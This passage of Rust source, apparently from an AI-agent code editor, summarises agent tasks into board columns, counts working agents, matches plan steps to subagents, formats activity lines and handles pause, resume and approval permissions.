//! Tasks: what the redesign calls a piece of work given to the agents. A
//! task is one agent session (its chat): its title, the agents working on
//! it (the session's workers, by role), its plan, what it is waiting on you
//! for, and the files it changed. The top bar, the status bar, the agents
//! panel and the Agents view all read tasks from here, so they agree.
//!
//! Where a task stands is one of four columns: it needs you (an approval or
//! a question), it is working, it is ready to review (finished, with
//! changes nobody has kept or undone yet), or it is done.

pub mod branch;
pub mod budget;
pub mod offers;

pub use offers::{Does, Offer, Waits};

use std::{
    collections::{HashMap, HashSet},
    path::Path,
    sync::Arc,
    time::{Duration, Instant},
};

use dove_agents::{Item, PlanStatus, RunOutcome, Status, Subagent, TaskState, ToolKind, ToolStatus};
use gpui_kit::*;

use crate::{
    agents::{AgentSession, AgentSessionEvent, AgentStore},
    changes::{ChangeSet, LineCounts},
    kit::{Role, StepState},
};

/// Where a task stands: the Agents view's columns, in their order.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum Column {
    NeedsYou,
    Working,
    ReadyToReview,
    Done,
}

impl Column {
    pub const ALL: [Column; 4] = [Column::NeedsYou, Column::Working, Column::ReadyToReview, Column::Done];

    pub fn label(self) -> &'static str {
        match self {
            Column::NeedsYou => "Needs you",
            Column::Working => "Working",
            Column::ReadyToReview => "Ready to review",
            Column::Done => "Done",
        }
    }
}

/// The column of a task whose session is in `status`, from whether it waits
/// on you, whether any of its agents works, how many changed files are
/// still pending and whether you reviewed them. One dove's closing cut off
/// waits for your Resume.
pub fn column(status: &Status, needs_you: bool, working: bool, pending_files: usize, reviewed: bool) -> Column {
    if needs_you || matches!(status, Status::NeedsYou | Status::Interrupted) {
        Column::NeedsYou
    } else if working || matches!(status, Status::Working | Status::Starting) {
        Column::Working
    } else if pending_files > 0 && !reviewed {
        Column::ReadyToReview
    } else {
        Column::Done
    }
}

/// One agent of a task, as a card or a plan lists it: "Worker  editing
/// vt/parser.rs".
#[derive(Clone, Debug, PartialEq)]
pub struct AgentLine {
    /// The runtime's name for it ("Worker1"), to address it.
    pub name: Arc<str>,
    pub role: Role,
    /// What it is doing, why it waits ("waits for Worker"), or what it left
    /// you ("4 lines to keep").
    pub activity: SharedString,
    pub working: bool,
    /// Not started yet, or idle until another agent is done: still on the
    /// task, so it counts among "5 agents working" (39321, 6110).
    pub waiting: bool,
    /// Stopped on a request of its own, waiting for your answer: on the
    /// task, but not at work (the status bar's "3 agents working" leaves it
    /// out, 29131).
    pub needs_you: bool,
    /// Lines it changed that nobody kept or undid yet.
    pub to_keep: usize,
}

/// What a task waits on you for: an agent's request ("Reviewer wants to
/// run") and what it asks about (the command), or a pause or a question,
/// with the answers every place offers for it ([`offers::offers`]).
#[derive(Clone, Debug, PartialEq)]
pub struct Request {
    /// The approval's id, to answer it.
    pub id: Arc<str>,
    pub title: SharedString,
    pub detail: Option<SharedString>,
    pub waits: Waits,
    pub offers: Vec<Offer>,
}

impl Request {
    /// What a pause says it stopped ("Paused: same failing command ×3");
    /// `None` for a permission or a question.
    pub fn paused(&self) -> Option<String> {
        offers::paused(self.waits, &self.title, self.detail.as_deref())
    }
}

/// A task, summed up for a card, a row or a count.
#[derive(Clone)]
pub struct TaskSummary {
    pub session: Entity<AgentSession>,
    pub title: SharedString,
    pub column: Column,
    pub agents: Vec<AgentLine>,
    /// An answer with no agents and no edits ("why does cargo check run
    /// twice?").
    pub answer: bool,
    /// No agents, and its lead changes files or runs commands itself: it
    /// works alone ("Working alone"), it doesn't just answer.
    pub alone: bool,
    pub steps: Vec<StepState>,
    /// How full the context is, 0..=1.
    pub context: f32,
    pub started: Instant,
    pub last_activity: Instant,
    pub files: usize,
    pub added: usize,
    pub removed: usize,
    pub request: Option<Request>,
    pub cost: Option<f64>,
    /// What it stopped on, when it or one of its agents failed.
    pub failure: Option<Failure>,
    /// What became of it once done: kept, merged, undone or answered.
    pub outcome: Outcome,
    /// Held by Settings › Agents › Tasks at once: it waits in Working for a
    /// free slot, nothing at work on it yet.
    pub queued: bool,
    /// Another task at work in its folder, the same working tree (a task on
    /// a branch of its own has a folder of its own): its title. Both edit
    /// the same files.
    pub shares_folder: Option<SharedString>,
}

impl TaskSummary {
    /// Steps done and steps in all ("2 of 4").
    pub fn progress(&self) -> (usize, usize) {
        let done = self.steps.iter().filter(|step| **step == StepState::Done).count();
        (done, self.steps.len())
    }

    /// Agents working on it now.
    pub fn working_agents(&self) -> usize {
        let agents = self.agents.iter().filter(|agent| agent.working).count();
        if agents == 0 && self.column == Column::Working && !self.queued { 1 } else { agents }
    }

    /// Agents still on it: working, or waiting for their turn (a planned
    /// Tester "after Worker"). The status bar's and the board's "N agents
    /// working" count these.
    pub fn agents_on_it(&self) -> usize {
        let agents = self.agents.iter().filter(|agent| agent.working || agent.waiting).count();
        if agents == 0 && self.column == Column::Working && !self.queued { 1 } else { agents }
    }
}

/// Tasks you marked reviewed: they leave Ready to review for Done even
/// with changes still in them (you kept or left them on purpose).
#[derive(Default)]
struct Reviewed(HashSet<EntityId>);

impl Global for Reviewed {}

/// Move `session`'s task out of Ready to review, into Done.
pub fn mark_reviewed(session: &Entity<AgentSession>, cx: &mut App) {
    cx.default_global::<Reviewed>().0.insert(session.entity_id());
    cx.refresh_windows();
}

fn reviewed(session: &Entity<AgentSession>, cx: &App) -> bool {
    cx.try_global::<Reviewed>().is_some_and(|reviewed| reviewed.0.contains(&session.entity_id()))
}

/// Tasks whose changes you undid as one step (the board's "Undo this
/// task"): their outcome is "Undone".
#[derive(Default)]
struct Undone(HashSet<EntityId>);

impl Global for Undone {}

/// Mark `session`'s task undone: its changes were put back.
pub fn mark_undone(session: &Entity<AgentSession>, cx: &mut App) {
    cx.default_global::<Undone>().0.insert(session.entity_id());
    cx.refresh_windows();
}

fn undone(session: &Entity<AgentSession>, cx: &App) -> bool {
    cx.try_global::<Undone>().is_some_and(|undone| undone.0.contains(&session.entity_id()))
}

/// Every task of the project, needs-you first, then by latest activity.
pub fn tasks(cx: &App) -> Vec<TaskSummary> {
    tasks_of(front_root(cx).as_deref(), cx)
}

/// [`tasks`] of the project at `root` (none: every task): a window's own
/// project, which a window behind another doesn't find in `PaneDeps`.
pub fn tasks_of(root: Option<&std::path::Path>, cx: &App) -> Vec<TaskSummary> {
    sorted(cx, project_filter(root))
}

/// Every task of every project, as [`tasks`] orders them: the tray's, which
/// stands for the whole app.
pub fn all_tasks(cx: &App) -> Vec<TaskSummary> {
    sorted(cx, |_| true)
}

fn sorted(cx: &App, keep: impl Fn(&AgentSession) -> bool) -> Vec<TaskSummary> {
    let mut tasks: Vec<TaskSummary> = AgentStore::read_global(cx)
        .sessions()
        .iter()
        .filter(|session| keep(session.read(cx)))
        .map(|session| summarize(session, cx))
        .collect();
    tasks.sort_by(|a, b| a.column.cmp(&b.column).then(b.last_activity.cmp(&a.last_activity)));
    tasks
}

/// The folder of the project the window in front shows.
fn front_root(cx: &App) -> Option<std::path::PathBuf> {
    cx.try_global::<crate::panes::PaneDeps>().map(|deps| deps.project.read(cx).root().to_path_buf())
}

/// Whether a session is a task of the project at `root`: started in its
/// folder, or in one of its task worktrees (a task "on new branch").
/// Other projects' tasks keep running and show when you switch back to
/// them. With no project open, every task is.
fn project_filter(root: Option<&std::path::Path>) -> impl Fn(&AgentSession) -> bool + use<> {
    let root = root.map(std::path::Path::to_path_buf);
    let trees = root.as_deref().map(crate::shell::branches::task_trees);
    move |session: &AgentSession| belongs(root.as_deref(), trees.as_deref(), session.cwd())
}

/// [`project_filter`]'s rule: a task working in `cwd` is the project's at
/// `root` (none: every task is) when it works in the project or in its
/// task worktrees' folder `trees`.
pub(crate) fn belongs(root: Option<&std::path::Path>, trees: Option<&std::path::Path>, cwd: &std::path::Path) -> bool {
    use dove_os::paths::within;
    root.is_none_or(|root| within(root, cwd)) || trees.is_some_and(|trees| within(trees, cwd))
}

/// Whether work in a folder is the project's at `root`: in the project, or
/// in one of its task worktrees (a task "on new branch"), as [`belongs`].
pub(crate) fn in_project(root: &std::path::Path) -> impl Fn(&std::path::Path) -> bool + use<> {
    let (root, trees) = (root.to_path_buf(), crate::shell::branches::task_trees(root));
    move |cwd| belongs(Some(&root), Some(&trees), cwd)
}

/// Agents working and what waits on you, over the project's tasks: the
/// status bar's "5 agents working · 2 need you". A task counts its requests
/// with a card, or one when it waits without one, as the "need you"
/// popover lists them ([`crate::approvals::cards_or_one`]).
pub fn counts(cx: &App) -> (usize, usize) {
    counts_of(front_root(cx).as_deref(), cx)
}

/// [`counts`] over the tasks of the project at `root` (see [`tasks_of`]).
pub fn counts_of(root: Option<&std::path::Path>, cx: &App) -> (usize, usize) {
    let ours = project_filter(root);
    AgentStore::read_global(cx).sessions().iter().filter(|session| ours(session.read(cx))).fold((0, 0), |(working, needs), session| {
        let task = summarize(session, cx);
        let needs = needs + crate::approvals::cards_or_one(session.read(cx), task.column);
        // A task waiting for you can still have agents at work (the gutter
        // task's Worker while its Reviewer asks): they count too, the one
        // asking doesn't. A task the budget paused has none at work, like
        // one waiting for a free slot.
        let working = working
            + match task.column {
                _ if budget::holds(session, cx) => 0,
                Column::Working => task.agents_on_it(),
                Column::NeedsYou => task.agents.iter().filter(|agent| agent.working && !agent.needs_you).count(),
                _ => 0,
            };
        (working, needs)
    })
}

/// The project's tasks waiting for a free slot (Settings › Agents › Tasks
/// at once): the status bar's and the board's "1 waiting".
pub fn waiting_of(root: Option<&std::path::Path>, cx: &App) -> usize {
    crate::ai::queue::waiting_count(cx, project_filter(root))
}

/// What the tasks of every project but the one at `root` ask of you, as
/// [`counts_of`] counts it: the status bar's "1 needs you in another
/// project", so a pause shows whichever project is in front. With what
/// waits in the projects not opened since dove started
/// ([`crate::projects::unopened`]).
pub fn needs_elsewhere(root: &std::path::Path, cx: &App) -> usize {
    needs_outside(root, AgentStore::read_global(cx).sessions(), cx) + crate::projects::unopened::count_outside(root, cx)
}

/// [`needs_elsewhere`] over `sessions`.
fn needs_outside(root: &std::path::Path, sessions: &[Entity<AgentSession>], cx: &App) -> usize {
    let ours = project_filter(Some(root));
    sessions
        .iter()
        .filter(|session| !ours(session.read(cx)))
        .map(|session| crate::approvals::cards_or_one(session.read(cx), summarize(session, cx).column))
        .sum()
}

/// `session`'s task.
pub fn summarize(session: &Entity<AgentSession>, cx: &App) -> TaskSummary {
    let s = session.read(cx);
    // Lines each agent left to keep: the task's change set's, once one is
    // made.
    let set = crate::changes::sessions::existing(session, cx);
    let to_keep = |agent: &Subagent| set.as_ref().map_or(0, |set| lines_to_keep(set.read(cx), &agent.id));
    let mut agents: Vec<AgentLine> = s.subagents().iter().map(|agent| agent_line(agent, s.subagents(), to_keep(agent))).collect();
    let keeping = s.subagents().iter().find(|agent| to_keep(agent) > 0).map(agent_role);
    agents.extend(planned(s.items(), s.subagents(), keeping));
    let working = agents.iter().any(|agent| agent.working);
    let work = s.work();
    let files = work.files().len();
    let (added, removed) = work.totals();
    let on_branch = branch::unmerged(session, cx);
    let pending = pending_files(set.as_ref().map(|set| set.read(cx).files().len()), files, on_branch.as_ref());
    // A run that was stopped failed nothing, whatever its lead's last turn
    // said: it reads Stopped, with Resume, in its column.
    let failure = if was_stopped(s) { None } else { failure(s.status(), s.subagents()) };
    // A task held by Settings › Agents › Tasks at once waits in Working;
    // one kept from before dove closed, waiting for Start, needs you.
    let waiting = crate::ai::queue::waiting_prompt(session, cx);
    let column = if failure.is_some() || crate::ai::queue::parked(session, cx) {
        Column::NeedsYou
    } else if waiting.is_some() {
        Column::Working
    } else {
        until_read(column(s.status(), s.needs_you(), working, pending, reviewed(session, cx)), branch::unread(session, cx))
    };
    // A wait that retries by itself (sheet 151912) is nothing to answer.
    let request = s.approvals().find(|approval| !crate::flow_runs::trouble::waits_by_itself(&approval.id)).map(|approval| Request {
        id: approval.id.clone(),
        title: approval.title.clone().into(),
        detail: approval.detail.clone().map(SharedString::from),
        waits: Waits::of(approval),
        offers: offers::offers(approval),
    });
    // Held, it is no answer yet: nothing has read its prompt. Commits on a
    // branch of its own are work, whatever made them.
    let answer = waiting.is_none() && agents.is_empty() && files == 0 && on_branch.is_none();
    let alone = waiting.is_none() && agents.is_empty() && (files > 0 || works_alone(s.items()));
    let queued = waiting.is_some();
    let shares_folder = s.is_working().then(|| other_at_work_in(session, cx)).flatten();
    TaskSummary {
        session: session.clone(),
        title: title_of(session, cx),
        column,
        answer,
        alone,
        queued,
        steps: plan_steps(s.items(), s.subagents(), s.board(), column == Column::NeedsYou),
        context: s.usage().context_used.unwrap_or(0.),
        started: s.started_at(),
        last_activity: s.last_activity(),
        files,
        added,
        removed,
        request,
        cost: crate::spending::task_cost(s),
        failure,
        // A task on a branch of its own came to what its branch changed;
        // else to what its last run changed, across resumes and its
        // workers' edits, or what its lead edited, whichever is more.
        outcome: {
            let run = s.flow().and_then(|flow| flow.run.as_ref()).and_then(|run| run.finished.as_ref()).and_then(|finished| finished.files);
            let files = outcome_files(files, run, branch::of(session, cx).map(|branch| branch.files));
            if was_stopped(s) && !undone(session, cx) {
                Outcome::Stopped { files }
            } else {
                Outcome::of(answer, files, s.merged_held() || branch::merged(session, cx), undone(session, cx), on_branch.is_some())
            }
        },
        agents,
        shares_folder,
    }
}

/// The title of another task at work in `session`'s folder: two tasks there
/// change one working tree.
pub fn other_at_work_in(session: &Entity<AgentSession>, cx: &App) -> Option<SharedString> {
    let cwd = session.read(cx).cwd();
    let others = AgentStore::read_global(cx).sessions().iter().filter(|other| other.entity_id() != session.entity_id());
    let other = first_in(cwd, others.map(|other| (other.read(cx).cwd(), other.read(cx).is_working(), other)))?;
    Some(title_of(other, cx))
}

/// The first of `others` (folder, at work, what) at work in `cwd`.
fn first_in<'a, T>(cwd: &std::path::Path, others: impl IntoIterator<Item = (&'a std::path::Path, bool, T)>) -> Option<T> {
    others.into_iter().find(|(folder, working, _)| *working && *folder == cwd).map(|(_, _, other)| other)
}

/// What starting a task in a folder another task is at work in says: the
/// two change one working tree.
pub fn shared_folder_note(other: &str) -> String {
    format!("“{other}” is at work in this folder too: both tasks change the same files. To keep them apart, start one from Ctrl K, on a new branch.")
}

/// What a card of a task sharing its folder says.
pub fn shares_folder_line(other: &str) -> String {
    format!("Shares this folder with “{other}”")
}

/// What a task's card and row say while its lead works alone.
pub const WORKING_ALONE: &str = "Working alone · no other agents";

/// A command the lead has run this long shows on its card as itself and
/// its minutes: a server it started in the foreground, or a command
/// stuck, is plain to see.
const LONG_COMMAND: Duration = Duration::from_secs(120);

/// [`WORKING_ALONE`], or what the lead is at right now: a command running
/// (a `sleep 45` is no planning; one running for minutes names itself),
/// or files being changed. `running_for`: how long a call has run.
pub(crate) fn alone_line(items: &[Item], running_for: impl Fn(&dove_agents::ItemId) -> Option<Duration>) -> String {
    let since = items.iter().rposition(|item| matches!(item, Item::User { .. })).map_or(items, |ix| &items[ix + 1..]);
    let running = since.iter().rev().find_map(|item| match item {
        Item::Tool(call) => Some(call),
        _ => None,
    });
    match running {
        Some(call) if matches!(call.status, ToolStatus::Pending | ToolStatus::Running) => match call.kind {
            ToolKind::Execute => match running_for(&call.id).filter(|ran| *ran >= LONG_COMMAND) {
                Some(ran) => {
                    let command = call.input.as_ref().and_then(|input| input.get("command")).and_then(|command| command.as_str());
                    format!("Running `{}` for {} min", short_command(command.unwrap_or(&call.title)), ran.as_secs() / 60)
                }
                None => "Running a command · no other agents".to_owned(),
            },
            ToolKind::Edit | ToolKind::Delete | ToolKind::Move => "Editing files · no other agents".to_owned(),
            _ => WORKING_ALONE.to_owned(),
        },
        _ => WORKING_ALONE.to_owned(),
    }
}

/// A command line as a card names it: its program and the words before
/// the first option, past a leading `cd <dir> &&` (`cd web && npx vite
/// preview --port 4173` → `npx vite preview`), three words and 40
/// characters at most.
fn short_command(line: &str) -> String {
    const MAX: usize = 40;
    let line = line.lines().next().unwrap_or_default().trim();
    let line = match line.split_once("&&") {
        Some((first, rest)) if first.trim_start().starts_with("cd ") => rest.trim(),
        _ => line,
    };
    let words: Vec<&str> = line.split_whitespace().take_while(|word| !word.starts_with('-')).take(3).collect();
    let short = if words.is_empty() { line.split_whitespace().next().unwrap_or_default().to_owned() } else { words.join(" ") };
    if short.chars().count() > MAX { format!("{}…", short.chars().take(MAX - 1).collect::<String>()) } else { short }
}

/// Whether the lead, since the last prompt in `items`, changed files or ran
/// a command itself, rather than only reading and answering.
pub(crate) fn works_alone(items: &[Item]) -> bool {
    let since = items.iter().rposition(|item| matches!(item, Item::User { .. })).map_or(items, |ix| &items[ix + 1..]);
    since.iter().any(|item| {
        matches!(item, Item::Tool(call) if matches!(call.kind, ToolKind::Edit | ToolKind::Delete | ToolKind::Move | ToolKind::Execute))
    })
}

fn agent_line(agent: &Subagent, all: &[Subagent], to_keep: usize) -> AgentLine {
    let role = Role::of_agent(agent.agent.as_deref().unwrap_or("worker"));
    let working = matches!(agent.status, Status::Working | Status::NeedsYou);
    let activity = match &agent.status {
        Status::NeedsYou => "needs you".to_string(),
        Status::Working => agent.activity.as_deref().map(short_activity).unwrap_or_else(|| first_line(&agent.task)),
        Status::Starting => "starting".into(),
        Status::Failed(error) if &**error == ABORTED => "stopped".into(),
        Status::Failed(error) => first_line(error),
        Status::Done | Status::Exited if to_keep == 1 => "1 line to keep".into(),
        Status::Done | Status::Exited if to_keep > 1 => format!("{to_keep} lines to keep"),
        Status::Done | Status::Exited => "done".into(),
        Status::Interrupted => "stopped".into(),
        // Idle beside a working agent: it waits for that one.
        Status::Idle => match all.iter().find(|other| other.id != agent.id && matches!(other.status, Status::Working)) {
            Some(other) => format!("waits for {}", other.name),
            None => first_line(&agent.task),
        },
    };
    let waiting = matches!(agent.status, Status::Starting | Status::Idle);
    let needs_you = matches!(agent.status, Status::NeedsYou);
    AgentLine { name: agent.id.clone(), role, activity: activity.into(), working, waiting, needs_you, to_keep }
}

/// The plan's steps for a role whose agent the lead hasn't started yet
/// ("Tester: cover 0 ms"), as agents waiting ([`waits_for`]): "Tester
/// waits for Worker".
fn planned(items: &[Item], all: &[Subagent], keeping: Option<Role>) -> Vec<AgentLine> {
    let rows = plan_rows(items, all);
    rows.iter()
        .filter(|row| row.agent.is_none() && row.status != PlanStatus::Done)
        .filter_map(|row| {
            let role = row.role?;
            let activity = match waits_for(&rows, all, role, keeping) {
                Some(busy) => format!("waits for {}", busy.label()),
                None => row.text.clone(),
            };
            Some(AgentLine { name: role.label().into(), role, activity: activity.into(), working: false, waiting: true, needs_you: false, to_keep: 0 })
        })
        .collect()
}

/// Whom `role`'s step waits for while it hasn't started, as the cards say
/// it ("Tester  after Worker", 4315 and 7996 alike): the plan's Worker,
/// whose work the others review and test; in a plan without one, the role
/// whose lines are still to keep (`keeping`), else the agent at work.
pub fn waits_for(rows: &[PlanRow], agents: &[Subagent], role: Role, keeping: Option<Role>) -> Option<Role> {
    let has_worker = rows.iter().any(|row| row.role.or_else(|| row.agent.and_then(|ix| agents.get(ix)).map(agent_role)) == Some(Role::Worker));
    let busy = if has_worker {
        Some(Role::Worker)
    } else {
        keeping.or_else(|| agents.iter().find(|agent| matches!(agent.status, Status::Working | Status::NeedsYou)).map(agent_role))
    };
    busy.filter(|busy| *busy != role)
}

fn first_line(text: &str) -> String {
    text.lines().next().unwrap_or_default().trim().to_string()
}

/// What an agent does, as a card, a row or the plan says it, from its
/// latest call's title: `$ cargo test -p dove-git gutter::` is "running
/// cargo test", `edit: crates/dove-terminal/src/vt/parser.rs` "editing
/// vt/parser.rs" (the file and its folder, unless that is just `src`:
/// "editing tree.rs"), `read: Cargo.toml` "reading Cargo.toml", `search:
/// "walk" in src` "searching for walk". Anything else (its own words)
/// reads as it is, lowercased to follow the agent's name ("Worker
/// benchmarking tree.rs").
pub fn short_activity(title: &str) -> String {
    let title = title.trim();
    if let Some(command) = title.strip_prefix("$ ") {
        let mut words = command.split_whitespace();
        let Some(program) = words.next() else { return title.to_string() };
        // The subcommand ("cargo test"), not a flag or a path.
        return match words.next().filter(|word| word.chars().next().is_some_and(char::is_alphabetic) && word.chars().all(|c| c.is_alphanumeric() || c == '-')) {
            Some(sub) => format!("running {program} {sub}"),
            None => format!("running {program}"),
        };
    }
    let own_words = || {
        let mut chars = title.chars();
        match (chars.next(), chars.next()) {
            // "PR #42", "README": a name, not a sentence's first word.
            (Some(first), Some(second)) if !second.is_uppercase() => first.to_lowercase().chain(title.chars().skip(1)).collect(),
            _ => title.to_string(),
        }
    };
    let Some((tool, subject)) = title.split_once(": ") else { return own_words() };
    let verb = match tool {
        "edit" | "write" | "ast_edit" | "notebook" => "editing",
        "read" => "reading",
        "search" | "grep" => "searching for",
        _ => return own_words(),
    };
    let subject = subject.trim();
    if verb == "searching for" {
        let query = subject.strip_prefix('"').and_then(|rest| rest.split_once('"')).map_or(subject, |(query, _)| query);
        return format!("{verb} {query}");
    }
    // "crates/a.rs +2 more": the file, shortened, and the rest.
    let (path, more) = subject.split_once(" +").map_or((subject, None), |(path, more)| (path, Some(more)));
    let parts: Vec<&str> = path.split(['/', '\\']).filter(|part| !part.is_empty()).collect();
    let from = parts.len().saturating_sub(if parts.len() >= 2 && parts[parts.len() - 2] == "src" { 1 } else { 2 });
    let short = parts[from..].join("/");
    match more {
        Some(more) => format!("{verb} {short} +{more}"),
        None => format!("{verb} {short}"),
    }
}

/// A task's title: the agent's, or, until it gives one (when its first turn
/// ends), the first line of what it was asked, so a busy task never reads
/// as the agent's name.
pub fn title(session: &AgentSession) -> SharedString {
    if session.has_title() {
        return session.title();
    }
    session
        .items()
        .iter()
        .find_map(|item| match item {
            Item::User { text, .. } => Some(first_line(text)).filter(|line| !line.is_empty()).map(SharedString::from),
            _ => None,
        })
        .unwrap_or_else(|| session.title())
}

/// [`title`], and for a task waiting for a free slot that has been asked
/// nothing yet, the first line of the prompt it starts with. (A follow-up
/// waiting for a slot leaves the task its title.)
pub fn title_of(session: &Entity<AgentSession>, cx: &App) -> SharedString {
    let s = session.read(cx);
    if s.items().iter().any(|item| matches!(item, Item::User { .. })) {
        return title(s);
    }
    crate::ai::queue::waiting_prompt(session, cx)
        .map(|prompt| first_line(&prompt))
        .filter(|line| !line.is_empty())
        .map_or_else(|| title(s), SharedString::from)
}

/// Why a task stopped: it or one of its agents failed. A failed task needs
/// you ("The task moves to Needs you").
#[derive(Clone, Debug, PartialEq)]
pub struct Failure {
    /// Who failed: a subagent's role, a Worker for the lead.
    pub who: Role,
    /// The failed subagent's name; `None` for the lead.
    pub agent: Option<Arc<str>>,
    pub error: SharedString,
}

/// What a task whose lead is in `status` stopped on: its own failure, else
/// a failed agent's while nothing else of it works. An agent cut off by a
/// Stop ([`ABORTED`]) failed nothing: you stopped it.
pub fn failure(status: &Status, agents: &[Subagent]) -> Option<Failure> {
    if let Status::Failed(error) = status {
        return Some(Failure { who: Role::Worker, agent: None, error: first_line(error).into() });
    }
    let busy = |status: &Status| matches!(status, Status::Working | Status::NeedsYou | Status::Starting);
    if busy(status) || agents.iter().any(|agent| busy(&agent.status)) {
        return None;
    }
    agents.iter().find_map(|agent| match &agent.status {
        Status::Failed(error) if &**error != ABORTED => Some(Failure {
            who: agent_role(agent),
            agent: Some(agent.id.clone()),
            error: first_line(error).into(),
        }),
        _ => None,
    })
}

/// What the runtime says of an agent whose run was cut off: its task was
/// stopped (Stop, "Stop, keep changes") while it ran.
const ABORTED: &str = "Aborted.";

/// Whether an agent with `status` was cut off by its task's stop.
pub fn aborted(status: &Status) -> bool {
    matches!(status, Status::Failed(error) if &**error == ABORTED)
}

/// A subagent's role, by the agent definition it runs.
pub fn agent_role(agent: &Subagent) -> Role {
    Role::of_agent(agent.agent.as_deref().unwrap_or("worker"))
}

/// The subagent `name` names (its id, or the name its lead gave it).
pub fn find_agent<'a>(agents: &'a [Subagent], name: &str) -> Option<&'a Subagent> {
    agents.iter().find(|agent| &*agent.id == name || agent.name == name)
}

/// One step of a task's plan as its card draws it: what it is, its state
/// in the plan, and the agent doing it (an index into the session's
/// subagents); a step with no agent is the lead's own, unless it names a
/// role ("Tester: cover 0 ms"): then it is that role's, to start later.
#[derive(Clone, Debug, PartialEq)]
pub struct PlanRow {
    pub text: String,
    pub status: PlanStatus,
    pub agent: Option<usize>,
    /// The role the step names, when it leads with one.
    pub role: Option<Role>,
}

/// The plan's steps with their agents: the latest plan in the transcript,
/// each step matched to the agent started for it (a step that leads with
/// its role, "Reviewer: check the fallback order", or one whose text is
/// the agent's task), then the lead's direct agents no step names, each as
/// a step of its own.
pub fn plan_rows(items: &[Item], agents: &[Subagent]) -> Vec<PlanRow> {
    let entries = items.iter().rev().find_map(|item| match item {
        Item::Plan { entries, .. } => Some(entries.as_slice()),
        _ => None,
    });
    let mut taken = vec![false; agents.len()];
    let mut rows = Vec::new();
    for entry in entries.unwrap_or_default() {
        let (text, agent, role) = match role_prefix(&entry.text) {
            Some((role, rest)) => {
                let agent = (0..agents.len()).find(|&ix| !taken[ix] && agent_role(&agents[ix]) == role);
                (rest.to_string(), agent, Some(role))
            }
            None => {
                let agent = (0..agents.len()).find(|&ix| !taken[ix] && same_task(&entry.text, &agents[ix].task));
                (entry.text.trim().to_string(), agent, None)
            }
        };
        if let Some(ix) = agent {
            taken[ix] = true;
        }
        rows.push(PlanRow { text, status: entry.status, agent, role });
    }
    for (ix, agent) in agents.iter().enumerate() {
        if taken[ix] || agent.parent.is_some() {
            continue;
        }
        let status = match agent.status {
            Status::Done | Status::Exited => PlanStatus::Done,
            Status::Working | Status::NeedsYou | Status::Starting => PlanStatus::InProgress,
            _ => PlanStatus::Pending,
        };
        rows.push(PlanRow { text: first_line(&agent.task), status, agent: Some(ix), role: None });
    }
    rows
}

/// A step that leads with its role ("Worker: add the setting"): the role
/// and the rest.
fn role_prefix(text: &str) -> Option<(Role, &str)> {
    let (head, rest) = text.trim().split_once([':', '—'])?;
    let role = match head.trim().to_ascii_lowercase().as_str() {
        "worker" => Role::Worker,
        "reviewer" => Role::Reviewer,
        "tester" | "runner" => Role::Tester,
        _ => return None,
    };
    Some((role, rest.trim()))
}

/// Whether a step and an agent's task say the same thing: equal once
/// spacing, case and a final full stop are set aside, or one starting with
/// the other when that one is long enough to mean it.
fn same_task(step: &str, task: &str) -> bool {
    let normal = |text: &str| {
        let line = text.lines().map(str::trim).find(|line| !line.is_empty()).unwrap_or_default();
        line.split_whitespace().collect::<Vec<_>>().join(" ").trim_end_matches('.').to_lowercase()
    };
    let (step, task) = (normal(step), normal(task));
    if step.is_empty() || task.is_empty() {
        return false;
    }
    let (short, long) = if step.len() <= task.len() { (&step, &task) } else { (&task, &step) };
    step == task || (short.len() >= 12 && long.starts_with(short.as_str()))
}

/// What the user paused of a task: every agent of it ("Pause all"), or
/// some agents by name ("Pause Worker"). The runtime holds them
/// ([`dove_agents::Command::Hold`]): each stops before its next step and
/// goes on from there once resumed.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Pause {
    pub all: bool,
    pub agents: Vec<Arc<str>>,
}

impl Pause {
    /// Nothing of the task is paused.
    pub fn is_empty(&self) -> bool {
        !self.all && self.agents.is_empty()
    }

    /// Whether the agent called `name` waits.
    pub fn holds(&self, name: &str) -> bool {
        self.all || self.agents.iter().any(|agent| &**agent == name)
    }

    /// Pause `agent`, or every agent (`None`).
    fn hold(&mut self, agent: Option<&str>) {
        match agent {
            None => self.all = true,
            Some(agent) if !self.holds(agent) => self.agents.push(agent.into()),
            Some(_) => {}
        }
    }

    /// Resume `agent`, or (`None`) every agent, those paused one by one
    /// too, as the runtime does. One agent can't be resumed out of a
    /// "Pause all".
    fn release(&mut self, agent: Option<&str>) {
        match agent {
            None => *self = Pause::default(),
            Some(agent) => self.agents.retain(|held| &**held != agent),
        }
    }
}

/// What the user paused, by task.
#[derive(Default)]
struct Paused(HashMap<EntityId, Pause>);

impl Global for Paused {}

/// Pause agent `agent` of `session`'s task (by its name or id), or (`None`)
/// every agent of it, the lead too: each stops before its next step.
pub fn pause(session: &Entity<AgentSession>, agent: Option<&str>, cx: &mut App) {
    let name: Option<Arc<str>> = agent.map(|agent| {
        find_agent(session.read(cx).subagents(), agent).map_or_else(|| agent.into(), |found| found.name.as_str().into())
    });
    session.update(cx, |session, cx| session.command(dove_agents::Command::Hold { agent: name.clone(), held: true }, cx));
    cx.default_global::<Paused>().0.entry(session.entity_id()).or_default().hold(name.as_deref());
    cx.refresh_windows();
}

/// Let `agent` (or every paused agent of the task) go on.
pub fn resume(session: &Entity<AgentSession>, agent: Option<&str>, cx: &mut App) {
    let name: Option<Arc<str>> = agent.map(|agent| {
        find_agent(session.read(cx).subagents(), agent).map_or_else(|| agent.into(), |found| found.name.as_str().into())
    });
    session.update(cx, |session, cx| session.command(dove_agents::Command::Hold { agent: name.clone(), held: false }, cx));
    if let Some(pause) = cx.default_global::<Paused>().0.get_mut(&session.entity_id()) {
        pause.release(name.as_deref());
    }
    cx.refresh_windows();
}

/// What of `session`'s task the user paused.
pub fn paused(session: &Entity<AgentSession>, cx: &App) -> Pause {
    cx.try_global::<Paused>().and_then(|paused| paused.0.get(&session.entity_id())).cloned().unwrap_or_default()
}

/// Forget what the user paused of task `session` (it was stopped); `true`
/// when something was, for the runtime to let it go too.
pub fn forget_pause(session: EntityId, cx: &mut App) -> bool {
    if cx.try_global::<Paused>().is_none_or(|paused| paused.0.get(&session).is_none_or(Pause::is_empty)) {
        return false;
    }
    cx.default_global::<Paused>().0.remove(&session);
    cx.refresh_windows();
    true
}

/// Whether a task's agents ask before acting. Ask: they stop and ask
/// before running a command, and their edits wait for Keep. Always allow:
/// they don't stop, and every edit is kept as it lands (Undo still works).
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Permission {
    #[default]
    Ask,
    AlwaysAllow,
}

impl Permission {
